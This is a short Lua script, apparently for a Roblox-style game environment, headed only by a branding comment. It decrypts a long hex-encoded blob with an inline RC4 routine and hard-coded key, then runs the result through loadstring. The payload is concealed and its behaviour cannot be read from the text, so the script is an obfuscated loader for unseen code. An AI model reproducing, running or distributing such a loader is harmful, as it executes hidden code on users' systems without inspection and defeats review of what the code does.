--[[ ⚓ El Capitan on top ]]
local k="54d16c9174aea77ec5d82428ddf1cba143c9775aeb20e7594633c944456782ec"
local d="7f51d4654648d472af5fbf9f12739a778ab85ba68509e05ed31ffd13c5e8fb214041ce7acba60c7613394ffbbf927d30fd5e3b55f63d2bd16c41e31bc00aec552bda1873bee9f2773498d45506d3851fe4676385ca6141c75d7f0fb1039cb9f1e66af31cc0bcbd23d690844e2c7045cc8a2ea7863db3910acf78b8bfd2d9cbe58d2fe96505cb65e4477f34a48ff6d506d4aed823ce99b3ed02c51f74803a26c96d42ec16bf56cb9f68b81fcc1867f697cffd01c43692666b8aa63121042dd298184159ca66f930f4d323d9f3998dff59ec9eff21cc63399dac9f45e9b62bec91692037d547f5a0ccd0701f721622a469cea2c47de0bf680500447ccef8f153077741069cdcc090a7c0f821682c70d2fce46497b4964c2b77e732c08cec0c4ab452e75be16467dfe89d6b9d0def19b7262498981890fbf61c4a54c596a6cf2591ed249b57c8072f3f7f6d4fa8ca8238710c53c0abcc91b501b85b1e978c48c852473b390f0e8eee"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
